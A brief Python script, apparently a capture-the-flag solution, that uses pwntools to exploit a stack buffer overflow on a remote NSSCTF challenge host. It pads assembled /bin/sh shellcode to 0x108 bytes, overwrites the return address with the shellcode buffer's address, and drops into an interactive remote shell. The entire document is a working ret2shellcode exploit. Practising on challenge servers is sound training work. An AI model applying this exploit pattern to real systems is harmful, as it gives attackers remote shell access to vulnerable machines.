from pwn import *

p = remote('node5.anna.nssctf.cn', '24789')
# 先声明
context.arch = 'amd64'

_bin_sh = asm(shellcraft.sh())
buf2_p = 0x4040A0
# 0x100 + 8 = 0x108
p.sendline(_bin_sh.ljust(0x108, b'a') + p64(buf2_p))
p.interactive()